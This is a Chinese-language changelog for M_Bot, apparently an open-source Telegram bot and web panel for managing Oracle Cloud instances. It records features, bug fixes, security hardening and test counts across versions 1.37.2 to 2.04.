- CPU 优化第 4–6 轮：实例列表页取公网 IP 从逐台查改成批量查（1+2N 次 SDK 调用降到 2+N 次）；Web 层新增共享 OCI 数据缓存（web/oci_cache.py，实例/启动盘原始列表按账号+区域+compartment 缓存 30 秒，实例、配额、磁盘三个端点共用，配额汇总内部实例列表只取一次）；后台缓存预热线程（每 10 秒把快过期的缓存条目提前刷一遍，只保暖不点火，面板闲置时不产生后台调用）。冷请求系统 CPU 从 42% 降到约 13%，闲置 35 秒后点面板配额接口 0.0 秒返回
- 演示模式：设 MBOT_DEMO_MODE=1 后面板返回模拟数据，demo/demo 可免登录直进，写操作只返回假成功，不调 OCI、不改真实状态
- 访问统计从 Clarity 换成自建 Matomo（MBOT_MATOMO_URL / MBOT_MATOMO_SITE_ID，两项都配了才加载统计代码）
- Web 前端 JS 修复（实例列表、配额、磁盘等页面的显示与交互问题）
- 开机成功通知带 CPU 型号（拿不到时按 Shape 推断 AMD/ARM）
- 新机 root 密码支持固定密码：环境变量 MBOT_FIXED_ROOT_PASSWORD 非空时所有新机都用它（只记一个就行），未设置时回落到每台生成 UUID；密码只存在部署服务器的环境变量文件里，面板不存、不读、不展示

## [2.04] - 2026-11-25

- 任务管理可以删除任务（用户 2026-11-25 反馈）：已结束的任务操作列加“删除”按钮，确认后删掉任务记录和日志；运行中的任务没有删除按钮，须先取消（后端也拦：删运行中的任务报 400）。新增 DELETE /api/tasks/{id}、TaskRegistry.delete()、task_store.delete_record()；状态按当前语言显示（中文模式 DONE→已完成、CANCELLED→已取消、RUNNING→运行中、FAILED→失败等，英文模式显示英文原文），新增 i18n 的 TASK_STATUS_ZH 与 taskStatusLabel()，与实例/启动盘状态的既有本地化模式一致
- DNS 管理看不到删除按钮（用户 2026-11-25 反馈）：删除按钮代码本来就有，是“内容”列太宽把它挤出可视区了；修法：内容列加 dns-content 样式（限宽 320px、允许换行），操作列（编辑/删除）不再被挤出可视区
- 实例卡片 CPU 型号显示“未检测”（用户 2026-11-25 反馈）：没检测到型号时按 Shape 推断架构显示（A1.Flex→ARM、E2→AMD），已知形状不再显示“未检测”；检测到了仍显示具体型号。新增 instances.js 的 cpuModelLabel()，卡片与详情页共用
- 自动升级同时检查 nginx（用户 2026-11-25 要求）：每天凌晨 4 点的定时自动升级原来只查 mbot，现在同时查 mbot 与 nginx；两者都已是最新版时只记日志跳过，不碰服务；只升有新版的那一个。新增 install.sh 的 nginx_update_available()（apt 已装版 vs 候选版比对）与 upgrade_nginx()（--only-upgrade、--force-confold 保留现有配置、校验通过后重载）；mbot 检查失败时不再直接返回，会继续做 nginx 检查

## [2.03] - 2026-11-25

- 脱敏修复（用户 2026-11-25 发现）：公开版 install.sh 的注释里（546-547 行）写了用户的真实域名；修法：注释里的真实域名改成 example.com（中英文括号都改），公开版全树现已无该域名；面板的访问域名从未进过公开版；只改注释，未改任何功能代码

## [2.02] - 2026-11-25

- 绑定域名输二级域名后无反馈（用户 2026-11-25 手机实测）：根因是 python-telegram-bot 每 group 只跑第一个匹配的 handler，三个文字 handler 全在默认 group 0，先注册的改名/重装文字 handler 把所有纯文字消息吞了，绑定域名的 handler 永远跑不到；修法：文字 handler 按用途分 group（改名/重装 group 0、绑定域名 group 1、客户端工具 group 2、/oci 粘贴 group 3），各自只认自己的 user_data 状态；另加三道防线：绑定流程开始时清掉残留的 pending_input，改名/重装与客户端工具 handler 见到 bind_domain_pending 已选 Zone 时不消费，/oci handler 同样让路；顺带发现并修了 /oci 粘贴文本也被吞的同类问题；输完二级域名后必有明确反馈（成功/已存在/冲突确认/格式错/CF 报错各分支原有逻辑不变，现都能走到）
- “Message is not modified” 报错：全库 100 处 query.edit_message_text 改走 menu_tracker.safe_edit，编辑前先比对当前文本与 markup，完全相同时跳过编辑、不调 API；底层仍报时只记 debug，不刷 ERROR、不发给用户
- “Message to edit not found”：safe_edit 编辑失败（消息已删/不存在）时降级发新消息；全局 error_handler 里这条也不再把 Telegram 原文发给用户，改发人话“你点的那条消息已经不在了，请重新发送命令打开菜单”
- /domain DNS 列表看不到已绑定记录、删不了（用户 2026-11-25 手机实测）：Bot 端：列表里 A 记录且内容 IP 是 M_Bot 管理的实例公网 IP 时标“🔗 已绑定到实例 {名}”，末尾汇总已绑定条数；实例映射优先用缓存的实例列表，缓存为空时尽力从 OCI 拉一次，失败降级为无标注、不阻塞列表；删除选记录时已绑定的排前面并带 🔗 实例名，确认页加警告（已绑定：删后实例失去域名指向；MX/TXT/CNAME 等非地址记录：删可能影响邮件/验证）；删完回执“已删除 {记录}”，只删选中的一条。Web 端：GET /api/dns/zones/{zone_id}/records 每条记录加 bound_instance 字段（A 记录且 IP 等于实例公网 IP 时为实例显示名，否则 null；OCI 失败降级为全 null 不阻塞列表），前端显示“🔗 已绑定到实例 {名}”徽标，删除确认里对已绑定与 MX/TXT/CNAME 加警告
- 登录页 GitHub 链接去重与改名（用户 2026-11-25 手机实测）：2.01 加的“GitHub开源主页”那行删掉（与页脚“GitHub 项目”重复，登录页上两个 GitHub 链接），只留页脚一个；页脚“GitHub 项目”改名“GitHub 免费开源项目”，链接地址不变（仍指向 https://github.com/jimu2000/M_Bot，新标签页打开）；英文模式同步改（“GitHub Free Open Source Project”），登录页 GitHub 链接只出现一次
- /start 欢迎与主菜单加 GitHub（用户 2026-11-25）：/start 主菜单的“❤️ 一键测活”按钮换成“GitHub 免费开源项目”URL 按钮，点开 https://github.com/jimu2000/M_Bot；一键测活功能本身保留，仍在 /oracle 菜单第 15 项；/start 欢迎消息正文在“常用命令”上方加一行“GitHub 免费开源项目：https://github.com/jimu2000/M_Bot”，链接以纯文本显示出来，英文模式对应写 “GitHub Free Open Source Project: https://github.com/jimu2000/M_Bot”
- 脱敏修复（2.02 脱敏检查挖出）：救机 Netboot 向导的 TFTP 节点列表里硬编码了用户自备的新加坡节点真实 IP（2.01 已带进公开仓库）；修法：代码里只留示例占位地址 203.0.113.10，自己的节点改填环境变量 MBOT_TFTP_NODE（部署时写进 .160 的 /root/.rbot-clone.env 即可恢复原来的默认节点），Web API 的 ?tftp_server= 参数覆盖仍可用。注意：2.01 的 GitHub 历史里仍有这个 IP，须重写历史才能彻底清除（与待办的 Git 历史重写同一件事）
- ARM 面板全功能测试挖出的 Bug（测试对象是 v1.43.0 的 ARM 面板，2.01 里同样存在）：①高危：STOPPED 实例从实例列表消失——根因是后端 GET /api/instances 早就有 state=all（含全部非 TERMINATED 实例），但前端实例列表加载与 CPU 型号补拉两处一直调默认 state=running，停掉的实例从列表消失、没法从面板再点启动（升降配期间实例也会因非 RUNNING 消失）；修法：两处都改成 state=all，STOPPED 卡片有“启动”按钮；②中危核实：CPU 筛选未生效仍放行抢机——2.01 已修（guard 未配时置 cpu_unverified、通知显示“CPU 未验明”，面板建抢机默认带 7J13-only 筛选），本版加测试核实：显式传 target_cpu=7J13 且无 guard 密钥时，Grabber 不带 CPU 筛选、不调 make_cpu_check_hook、通知标 cpu_unverified、任务日志写明“未配置 guard 密钥”；③低危：Web SSH 终端横幅仍是旧品牌“R-BOT · Web SSH”，重画成 M_Bot 五字形横幅（M_BOT_ART），横幅行改成“M_Bot · Web SSH”，全库非测试源码里已无 R-BOT/R_Bot 残留；④低危：云报告启动盘计数短暂滞后——根因是 GET /api/cloud-report/summary 整份缓存 60 秒，终止/创建后 60 秒内仍是旧数，clear_cloud_report_cache 只被测试调用、mutation 处从未失效；修法：在报告会受影响的 mutation 处加失效调用（实例批量操作/单个启停重启/终止、从备份恢复、启动盘扩容与删除、抢机建机成功、换盘成功），与现有的实例/启动盘缓存失效并列；⑤低危：删备份的 confirm 必须走 query 参数——DELETE /api/boot-backups/{backup_id} 现同时接受 query ?confirm=true 与请求体 {"confirm": true}，都不传时 400 报错写明两种传法；⑥低危：建抢机时镜像架构与形状不匹配未事前校验——aarch64 镜像 + E2 形状要等抢机任务跑到 OCI 才报 InvalidParameter；修法：前端提交前用下拉选项的 data-arch 对形状要求的架构（E2 要 x86_64、A1 要 aarch64），不匹配直接报错；后端 POST /api/create 在 resolve_image_id 后同样校验（占位符的架构取自后缀不调 OCI，真实 OCID 查 image get 从显示名推断架构——OCI 的 image get 没有 architecture 字段，推断不出时不阻塞创建），不匹配返回 400 明文（写清镜像架构、形状要的架构、该换镜像还是改形状），不启动 Grabber

**验证**：全量测试 2941 个全过（2.01 基线 2893，净增 48 个）。新增用例：绑定域名分发 4、safe_edit 6、error_handler 2、Bot 域名标注与删除 12、Web 域名标注 6、登录页与 /start GitHub 3、STOPPED 实例列表 1、CPU 筛选核实 1、云报告缓存失效 1、删备份 body 确认 2、镜像架构校验 10、TFTP 节点环境变量 1。本版只做本地改动，未部署到服务器；部署后需真机验证（手机上绑定域名输二级域名有反馈、/domain 列表能看到已绑定标注并能删、停掉的实例仍在列表里能点启动、aarch64 镜像 + E2 形状提交即报不匹配）。

## [2.01] - 2026-11-25

- Web 中英文切换：顶栏右上角语言下拉（简体中文 / English）真正可用，默认中文；切换后整站文案（导航、按钮、标题、提示）跟着变，登录页没有顶栏、页内另放一个切换入口，共用同一套逻辑；语言选择存 localStorage（键 mbot-lang），刷新不丢；JS 动态渲染的文案也跟着切（概览页云报告表格与主机卡片、实例页状态徽标与已选台数等），覆盖登录、概览/云报告、实例、创建、设置/导航等主要页面；翻译字典在 web/static/js/i18n.js，data-i18n 标注静态文案；语言设置三个选项：中文、英文、跟随浏览器语言（选跟随后按浏览器语言自动切，只认 zh 开头→中文、en 开头→英文，俄文/日文/法文等其他语言一律回落到英文，面板永远不显示不支持的语言；手动选中文/英文后固定，不再跟随；“跟随”模式本身也存 localStorage，刷新后仍跟随）
- Bot 中英文切换：Telegram 机器人支持中文/英文切换，切换入口在 Oracle 菜单与主菜单底部的“🌐 Language”按钮 + /lang 命令；语言选择按用户存 tgbot/data/user_lang.json（0600，原子写入），每用户独立；切换后菜单、提示、按钮文案跟着变，覆盖主菜单、Oracle 菜单 1–44 项、实例/开机表单/配额/流量/费用等主流程；约 60 处深层文案（fmt_error、磁盘/备份、GFW、Bark、域名/CF、对象存储、后台通知）暂未覆盖；Web 与 Bot 的语言偏好各自独立存，不强制同步；翻译字典在 tgbot/i18n.py
- 云报告状态中文显示：概览页云报告表格里的实例状态改中文显示，RUNNING→运行中、TERMINATED→已终止、STOPPED→已停止、PROVISIONING→创建中、STARTING→启动中、STOPPING→停止中、TERMINATING→终止中、CREATING→创建中，未知状态兜底显示原文；英文模式下显示 OCI 原文；只改显示文字，数据与 GET /api/cloud-report/summary 不变；实例页状态徽标同步改中文
- GitHub 链接补齐：登录页“默认凭据请查看部署文档”那行上方再加一行“GitHub开源主页”，带链接 https://github.com/jimu2000/M_Bot（新标签页打开），页脚已有的“GitHub 项目”保留；内页顶栏 GitHub 图标（Feather 描边）在手机端（≤900px）与电脑端都可见、不被顶栏其他元素挤掉或隐藏（手机端收起 logo 副标题、缩间距、下拉限宽，图标 flex-shrink: 0）
- 静态文件防缓存：/static 挂载处加 Cache-Control: no-cache，浏览器每次加载都重新校验，不再按启发式缓存旧 JS/CSS（v1.45.0 云报告表格推上 .160 后手机 Safari 半天仍是旧文字版就是这个原因）；不用改模板里的 20 处静态引用、不用加 ?v= 版本号
- 自动升级定时任务去重：setup_auto_upgrade() 写 /etc/cron.d/mbot-auto-upgrade（每天凌晨 4 点）的同时，清理 root 本地 crontab 里旧的 mbot 自动升级任务（只删同时含 auto-upgrade 与 mbot/install.sh 的行，其余内容不动；crontab 为空或无 crontab 命令时不报错），只留新写的 cron.d，避免一天升级两次；MBOT_INSTALL_NO_AUTO_UPGRADE 非空时仍只删 cron.d 并跳过
- 开机成功通知加 CPU 型号：抢机时 guard SSH 实测的 CPU 型号顺下来（GrabResult 新增 cpu_model 字段，重启恢复时经任务记录一并保存），通知里“cpu类型”行有型号时显示具体型号（如“cpu类型：AMD EPYC 7J13”、A1 显示“cpu类型：Ampere Altra”），拿不到型号时回落到原来的 AMD/ARM，CPU 未验明提醒行保留；Bot 与面板双端同时改，TG 与 Bark 用同一份文本
- 面板抢机默认筛 CPU：Web 建 E2 抢机任务时 target_cpu 留空不再是不筛选，_run_grabber 按 cpu_policy.json 的允许型号（默认只留 7J13）自动补上，grab_spec 里同样带上，重启恢复时也筛；抢到后 M_Bot 自己走 guard SSH 验 CPU，非 7J13（如 7742/7551）自动释放并永删引导卷，不再靠人工 SSH 核查；抢到的型号写进任务日志（done 事件）与 cpu_models.json 缓存；guard 未配时任务日志与通知都明确写“CPU 未验明”（修了 cpu_filter_unavailable 事件不置 cpu_unverified 的缺口，Bot 与 Web 双端同修）；创建表单的“留空表示不筛选”提示已改成“留空默认只留 7J13”。Bot 端 E2 默认已是 7J13-only（TARGET_CPU），无需改
- 实例详情加“绑定域名”（Bot 与 Web 双端）：实例详情里加“🌐 绑定域名”入口，点开先选主域名（Cloudflare Zone，复用现有 /domain 与 cf_config 的凭据），再输二级域名（www/app 或 @ 表示根域名），建一条 A 记录指向实例公网 IP；建好后回显“完整域名 → IP”并提示 DNS 传播需要一点时间；无公网 IP 时 Web 按钮隐藏、Bot 提示无法绑定；二级域名只允许字母数字、-、_、. 或 @；同名 A 记录已存在时已同指则提示不用再建、不同指则确认覆盖后才更新；凭据未配时走现有 CF 凭据流程
- 全库注释清理：按用户定的注释规范，全库不必要的注释去掉（解释显而易见代码的、历史流水账、重复代码本身的），必须人工修改的地方才留注释且用中英文同时标注（配置项、需用户填的值、部署时要改的路径、复杂逻辑说明、安全警告、API 特殊行为）；共 187 个文件，删 1328 条、保留并补成双语 1527 条；测试文件同样处理
- 救机功能（Bot 与 Web 双端，菜单 44 / 救机页，ARM 实测结论已验证）：①安全恢复先建后删（备份→恢复盘→原生换盘→删旧盘，全程额度预检，不够先提示腾额度；旧盘是备份源盘时不自动删旧盘，留给用户手动处理）；②无盘救机按实测改成“从备份新建实例”向导（不做挂盘救回原实例的按钮：直接启动 409、从镜像建盘无此 API、恢复盘/克隆盘 attach 一律 409、无盘时原生换盘 400，五条路全灭；流程是选备份→恢复成盘→launch 新实例，复用原 SSH 密钥，并明示新 OCID、新公网 IP、旧实例无法复活；无备份时明确提示无法凭空恢复）；③孤儿盘检测清理按实测规则（无任何挂载记录 + 源自备份恢复，不能只看 AVAILABLE），标明占用额度，一键删除腾空间；④Netboot 救机向导（盘在、系统砖了：创建控制台连接、EFI Shell 命令、就近 TFTP 节点、netboot.xyz 菜单指引、Alpine 临时系统→DD 步骤，抢 ESC 与菜单方向键标为手动步骤）；⑤救机前置检查（开机/恢复/删盘/终止前自动检查实例状态、启动盘挂载、额度余量、备份源盘关系，给出能不能做、缺什么、风险是什么）；⑥控制台连接管理（一键创建/删除串行控制台连接，显示 SSH 连接命令；只接受 RSA 密钥，ed25519 会被 OCI 拒绝）；删盘前检查备份源盘关系，是源盘时拦截并说明后果。核心逻辑在 oci/rescue.py（Web 与 Bot 共用）与 oci/console.py，全部 mock 测试覆盖

**验证**：全量测试 2893 个全过（v1.45.0 基线 2691；2.01 新增 202 个：救机 82、Web 中英文 36、Bot 中英文 42、绑定域名 32、静态防缓存 1、自动升级去重 1、CPU 型号通知 3、CPU 筛选默认 5）。本版只做本地改动，未部署到服务器；部署后需真机验证（手机上切英文看整站文案、云报告中文状态、GitHub 链接手机/电脑端可见；救机功能需在真机上走一遍安全恢复与无盘救机流程）。

## [1.45.0] - 2026-11-25

注：本版原定 v1.44.0，发布前改号为 v1.45.0。
- 安装测试挖出的 5 个问题全修：①安装版 systemd 单元加 MBOT_WEB_ENV_FILE（面板与机器人读写 env 走安装版 /root/.mbot.env，不再写进 stray 的 ~/.rbot-clone.env，删账号 env_removed:false 修好）；②③多账号 compartment 缺口与 install.sh:422 占位符：安装时从 OCI 配置的 tenancy 推导 compartment，不再写 ocid1.tenancy.oc1..xxxxxxxx 占位符；面板/机器人侧占位符当未配置、从 tenancy 推导，干净安装+复制 oci_config 后未配 compartment 的账号也能显示；④cfdns 传播检查走公共解析器：lego 加 --dns.resolvers 1.1.1.1:53,8.8.8.8:53（不用本机 OCI 解析器 169.254.169.254 的 1800 秒负缓存），报错文案改准（不再误导说 Token 权限不对），失败时 lego 输出留一份日志；⑤更新模式 CERT_METHOD 也从 MBOT_INSTALL_CERT_METHOD 读，不再默认走 http
- 面板漏洞测试挖出的 3 项全修：⑥M-1 FastAPI 自动文档未授权暴露：create_app() 里 docs_url/redoc_url/openapi_url 全设 None（/docs、/redoc、/openapi.json 均 404）；⑦L-2 会话 Cookie 缺 Secure：登录会话 cookie 按请求协议决定 Secure（nginx HTTPS 时 Secure，http 直连与测试时不设，否则回环登录收不到 cookie）；⑧L-4 422 校验错误泄露服务器路径：校验错误处理器只返回字段级错误，不含文件路径与行号
- ⑨Ubuntu nft 空表不回落 UFW：install.sh 防火墙处理检测到空的 filter 表（无 input 链/规则）时回落启用 UFW，已有规则的表只警告；另补 ip6 filter
- ⑩两处 HTML 终止确认框实例名未转义：单个终止（tgbot/handlers.py）与批量终止（tgbot/handlers_extra.py）的实例名经 html.escape 转义
- ⑪nginx 安全加固同步进仓库（v1.43.0 已在本地改好）：安全响应头（HSTS/X-Frame-Options 等）、扫描器 UA 拦截、Cloudflare 真实 IP 三组变量进三个 HTTPS vhost 模板
- ⑫网页版加 GitHub 项目链接（https://github.com/jimu2000/M_Bot）：登录页登录框下方脚注区加“GitHub 项目”文字链接，内页顶栏加 GitHub 图标（Feather 描边，与其他图标同风格），均新标签页打开、低调不抢眼
- ⑬云报告改表格：概览页“云报告”卡片原来每区域一段密集文字，手机上看着乱；改成 HTML 表格（区域/实例/启动盘/A1/E2 五列：区域含中文名与 region 代码，实例分 RUNNING/TERMINATED，A1 含核与内存的已用/总量），每区域一行，查询失败的账号也占一行；表格包在 .table-wrap 里，小屏横向滚动、不溢出

**验证**：全量测试 2691 个全过（新增 16 个测试方法：安装脚本 5 个、compartment 配置 4 个、面板安全 3 个、HTML 转义 2 个、GitHub 链接 1 个、云报告表格 1 个；另有 5 个既有测试因 compartment 改动打 PROFILES 补丁，使其不依赖本机 oci_config）。本版只做本地+staging，未部署到服务器；部署后需真机验证。
- 安装脚本的 nginx 仓库从 stable 分支换成 mainline 分支：新装机器直接装上 nginx 最新版（如 1.31.10，与现有 4 台一致），不再停在 stable 的 1.30.x；仓库密钥与 signed-by 不变（mainline 与 stable 共用同一把签名密钥），加不上仓库时仍回落发行版版本

**验证**：全量测试 2672 个全过（test_install_script.py 新增 mainline 路径断言）。真机验证：一台测试机已按同一办法从 stable 1.30.8 切到 mainline 1.31.10，nginx -t 通过、面板登录页 200。

## [1.42.3] - 2026-11-25
- 纠正 v1.42.2 更新说明里的错误说法：iOS 的验证码自动填充不是只扫短信和邮件，它能从 Bark 推送通知里抓码（2026-11-24 晚真机实测，键盘显示"来自 Bark"+ 6 位码，点一下就填进去）；v1.25.0"从通知中心抓码自动填充，已实测"的说法是对的，v1.42.2 里说它是误判是错的。相关代码对比已核实：v1.25.0 与现在的登录页输入框、登录页 JS、Bark 推送标题正文都一字没动，早上不弹是 iOS 这边时灵时不灵（码到时键盘已开着、建议条不刷新），不是代码坏了；同改 auth.py 注释里的同一句错误说法

**验证**：仅文档与注释改动，无逻辑改动；全量测试 2672 个全过。

## [1.42.2] - 2026-11-25
- Bark 登录码通知点一下直接登录：send_bark 新增 url 参数（传了就放进加密前的 payload，不传时 payload 里不含 url 键，现有调用行为不变）；登录码 Bark 推送带上与正文相同的一键登录链接，点通知直接打开面板登录，不用再手动输 6 位码
- iOS 的验证码自动填充能从 Bark 通知里抓码（2026-11-24 晚实测，键盘显示"来自 Bark"+ 6 位码，点一下就填进去），但时灵时不灵；点通知直接登录是最稳的零输入路径（注：v1.42.2 发布时这条曾错写成"iOS 只扫短信和邮件"，于 v1.42.3 纠正）
- 注：1.42.1 未发布（原预留给 Markdown 启动确认回归修复，审计结论是代码无漏点、无需修复，故跳过该版本号）

**验证**：全量测试 2672 个全过（新增 4 个：tests/test_bark.py 2 个，传 url 时 payload 含 url、不传时不含 url 键；tests/test_phase5e_auth.py 2 个，登录码 Bark 的 url 就是 magic 登录链接、正文与 url 是同一条链接）。真机验证：部署后在手机上点一次 Bark 登录通知，确认直接打开面板并登录。

## [1.42.0] - 2026-11-25
- CPU 规则收紧为只留 7J13（用户定：7551 与 7745 都抛弃重抢）：tgbot/cpu_policy.py 的默认允许列表改成 ["7J13"]，确认页按钮与目标 CPU 文案随规则动态显示（"只抢 7J13"）；已有规则文件（tgbot/data/cpu_policy.json）里的列表仍优先于默认值，部署时需同步改掉
- 抢机任务持久化 + 启动恢复（更新版本不再丢正在抢机的任务）：抢机启动时把完整规格（账号/区域/compartment/全部 Grabber 参数/通知信息/已抢列表）写进共享任务记录的 grab_spec，每抢到一台更新一次；服务重启后本来源带规格的抢机任务自动恢复重跑（剩余台数 = 总数 - 已抢到），已抢满的标记完成并补发成功通知，无规格或非本来源的任务不恢复；token 从环境变量现读，绝不落盘；任务文件每次写盘都 chmod 0600（与 bark.json 同一先例），API 返回的任务视图剥掉 grab_spec
- Grabber 的 user_data 临时文件被外部删掉后能重建（之前只建一次，文件被误删后每次 launch 都因文件不存在失败）
- 通知可观测性：抢机成功通知无论成败都在任务日志里留一行结果（"通知：Telegram 已发送，Bark 已发送" / "Bark 未配置，已跳过"；部分失败沿用原有文案），机器人端同时记一条日志（进 journal），推送丢了有据可查
- 实例页 CPU 型号不再显示陈旧空值：实例列表请求不再走前端 15 分钟缓存（每次进页重新拉，后端 30 秒服务端缓存已足够保护）；渲染后若有实例的 CPU 型号为空，5 秒后带 refresh=1 重新拉一次列表，只更新卡片上的 CPU 型号文字
- 实例页启动盘弹窗加"恢复启动卷"按钮（在"备份启动卷"旁、"取消"之前），复用实例详情页已有的引导卷恢复流程与后端

**验证**：全量测试 2668 个全过（新增 17 个：tests/test_v1420_grab_resume.py，覆盖规格写盘、恢复重跑台数、已满标记完成、0600 权限、无规格/异源不恢复、user_data 重建、通知日志三种情况；另更新 CPU 规则相关的默认断言与文案断言）。真机验证：前端 CPU 补拉与恢复按钮需在浏览器里验证；部署后重启机器人验证抢机恢复。

## [1.41.1] - 2026-11-24
- 孤儿盘接口不再单独跑一遍查询：复用启动盘列表缓存再过滤（孤儿 = AVAILABLE 且未挂载，与 oci.volume.list_orphan_boot_volumes 的判断一致），冷加载约 5.0 秒 → 约 3.4 秒；启动盘页冷加载总计约 13.5 秒 → 约 5.1 秒（与 v1.41.0 更新说明一致）

**验证**：全量测试 2651 个全过（tests/test_phase5e_shapes.py 的孤儿盘缓存测试改成 2 个：复用列表缓存、refresh 绕过；tests/test_web_api.py 的 test_orphans 随新逻辑改 mock）。真机验证：部署后复测 /api/volumes/orphans 冷加载耗时。

## [1.41.0] - 2026-11-24
- CPU 筛选规则写进配置并真正接线（以前\"只抢 7J13\"是摆设，hook 从未注入）：新增 tgbot/cpu_policy.py，规则放 tgbot/data/cpu_policy.json（0600），默认只留 7J13/7745；抢机时把 guard 公钥拼进启动 SSH keys（新增 combined_boot_keys），Grabber 注入 cpu_check_hook，抢到先 SSH 验 CPU，不符就释放（永删引导卷）继续抢；CPU 查不到时暂留实例并标\"未验明\"，不释放未验明的机器；guard 密钥未配置时抢到即留并在详情里写明；机器人与网页抢机同步改，按钮文案随规则动态显示
- Grabber 的 target_cpu 支持列表（多型号任一匹配即留），hook 返回 None 或抛异常时按未验明暂留
- 机器人与网页的任务互通：两边共用 web/data/tasks.json（新增 tgbot/task_store.py，文件锁保护读-改-写，原子替换写盘），机器人里能看到网页的抢机任务，网页上能看到机器人的；任一端取消对方的任务时写 cancel_requested，另一端的监听线程置 stop_event 停下抢机；任务 ID 带来源前缀（bot-g1 / web-g1），旧版无前缀 ID 仍兼容；服务启动时只恢复本来源未结束的任务
- E2.1.Micro 规格显示加\"永久免费\"（机器人详情/预设与网页实例卡片/详情弹窗同步）
- 网页加载优化：启动盘列表与孤儿盘列表加 30 秒服务端缓存（与实例列表同款，refresh=1 绕过，扩容/改 VPU/删除/终止/恢复后自动清缓存）；挂载关系与实例名两个查询并行跑；实例页的实例与启动盘两个请求并行发，启动盘页的卷/孤儿盘、备份/配额各并行发；实测冷加载：实例页约 9.8 秒 → 约 4.7 秒，启动盘页约 13.5 秒 → 约 5.2 秒

**验证**：全量测试 2650 个全过（新增 74 个：tests/test_cpu_policy.py 24 个、tests/test_task_store.py 27 个、tests/test_web_grab_cpu.py 4 个，其余在 test_grabber.py、test_notify.py、test_v1220_cpu_tasks.py、test_tgbot_instance_list.py、test_web_api.py、test_phase5e_shapes.py；另修 3 处测试抢跑：POST 后立即读 Grabber call_args 的测试加等待、Grabber patch 提前退出的测试把等待留在 patch 里）。真机验证：.160 上 /api/instances 与 /api/volumes 各接口耗时实测后定方案；部署后复测冷加载耗时。

## [1.40.1] - 2026-11-24
- 修复点了"开始抢机"后收不到"抢机已启动"确认的问题：有 root 密码时启动回复整条走 Markdown 解析，实例名里的下划线（AMD_2026-11-25）被当成斜体标记、Telegram 拒绝发送（Can't parse entities）；动态的实例名现在先经 escape_markdown 转义再拼进消息，任务列表里的名字保持原样不转义

**验证**：全量测试 2576 个全过（新增 1 个回归测试 tests/test_boot_form_handlers.py 的 test_start_reply_escapes_underscore_in_name）。

## [1.40.0] - 2026-11-24
- 快捷开机（菜单 17）新增编辑与删除：每条配置一行三个按钮，🚀 开机 / ✏️ 编辑 / 🗑️ 删除；编辑把配置反向填进开机表单（新增 tgbot/boot_form.py 的 form_from_preset，旧版预设缺 cpu/os 时按形状与镜像反推），保存后原地更新、名字保持原样；删除先确认再删，删完刷新列表并显示已删除提示
- 修复抢机成功后通知里 IP 一直是"获取中"：原来只重试 3 次、每次隔 3 秒（不到 10 秒就放弃），OCI 分配公网 IP 经常要 30 秒以上；改成先等 60 秒（新增 oci/network.py 的 wait_for_public_ip），60 秒还没 IP 就先发通知、后台跟进线程继续等（新增 tgbot/notify.py 的 start_ip_followup，最长 10 分钟），IP 一出来补发一条 Telegram 消息；机器人与网页抢机同步改
- 修复新开的 Ubuntu 实例无法 root 登录：原来 user-data 只有改密码 + ssh_pwauth，但 Ubuntu 镜像默认 disable_root: true（root 的 key 被加强制命令，只能看到 "Please login as the user ubuntu"）且 PermitRootLogin 默认禁密码；build_user_data 现在加 disable_root: false + 写 sshd drop-in（PermitRootLogin yes）并 reload sshd（ssh/sshd 两个服务名都试）；机器人与网页共用同一个函数，一次改好

**验证**：全量测试 2575 个全过（新增 21 个：tests/test_network.py 4 个、tests/test_notify.py 3 个、tests/test_web_grab_notify.py 2 个、tests/test_boot_form.py 4 个、tests/test_boot_form_handlers.py 8 个；另有 12 个旧测试随新逻辑改 mock）。真机验证：.160 上 wait_for_public_ip 对已有 IP 的实例立即返回；新开的 Ubuntu 实例上手动验证 root 登录修复有效（清强制命令 + PermitRootLogin yes 后 ssh root 可登）；生成的 user-data 经 YAML 解析校验合法。

## [1.39.0] - 2026-11-24
- 新增定时自动升级：安装时自动设置 cron（每天凌晨 4 点服务器本地时间），跑 `install.sh auto-upgrade`；先比对本地与远端版本，已是最新版时只记日志不重启服务，有新版时才拉代码、装依赖、重启在跑或已设自启的服务并做健康检查
- 自动升级失败时发 Bark 通知（标题"M_Bot 自动升级失败"，含主机名、原因与日志路径；Bark 未配置或未开启时静默跳过，通知异常绝不影响升级流程）
- cron 用临时副本执行 install.sh，避免 git pull 更新 install.sh 本身时正在运行的脚本被改写；`MBOT_INSTALL_NO_AUTO_UPGRADE` 非空时不设 cron
- 新增子命令 `install.sh auto-upgrade`（手动跑一次检查+升级）与 `install.sh setup-auto-upgrade`（已有安装单独启用 cron，不动服务）；卸载时删掉自动升级 cron 与日志
- 修复 health_check 把已停用的机器人判为失败：机器人单元存在但已禁用+未运行时只报 info 跳过，不再 warn 并判失败（否则故意停掉机器人的机器每次自动升级都会误报失败）

**验证**：全量测试 2554 个全过（新增 tests/test_install_script.py 9 个）。真机验证：.101 上手动跑 auto-upgrade 报告"已是最新版"且服务未重启；.129 从 v1.31.0 经 upgrade 升到 v1.39.0 后启用 cron。

## [1.38.1] - 2026-11-24
- 修复删除账号后配置文件多出一个空行：remove_oci_profile 删掉末尾段后无条件补了一个 `\n`，而添加时根本不加分隔空行，导致删段后文件与原来不再逐字节一致；改成只删段内行、其余内容原样保留
- 修复升级时拉起被特意停掉的服务：`install.sh upgrade` 对所有已装服务无条件 restart，把停掉并禁用的机器人也拉起来了；改成只重启在跑或已设自启的服务

**验证**：全量测试 2545 个全过（新增 2 个：tests/test_web_oci_profiles.py 1 个，覆盖添加再删除后文件逐字节一致；tests/test_install_script.py 1 个，覆盖升级只重启在跑或已设自启的服务）。.160 真机验证：verify_v138.py 19/19 全过（假账号 FAKEDEL01 添加后删除，配置与 env 均逐字节还原）。

## [1.38.0] - 2026-11-24
- 云账户页已配置账号可删除：每行新增删除按钮（点按前二次确认），删除配置段 + compartment 环境变量；私钥文件只有在没有其他账号共用时才一并删除
- 删除保护：DEFAULT 是默认账号不能删；至少保留一个账号；面板列表删除后立即更新，机器人需重启后生效
- 新增接口 DELETE /api/profiles/{profile}；新增 tgbot/handlers_client.py 的 remove_oci_profile（文本级删段，其余内容逐字节保留）与 tgbot/config.py 的 remove_env_file_vars

**验证**：全量测试 2543 个全过（新增 tests/test_web_oci_profiles.py 7 个，覆盖删除成功与配置/env/私钥的清理、共用私钥保留、删 DEFAULT/删最后一个/未知账号/未登录的拒绝、删段不影响其他段与 [cloudflare] 段）。.160 真机验证：新建假账号 FAKEDEL01 后经接口删除，配置段、env 变量、私钥文件均已清理，三个真实账号逐项核对无变化。

## [1.37.2] - 2026-11-24
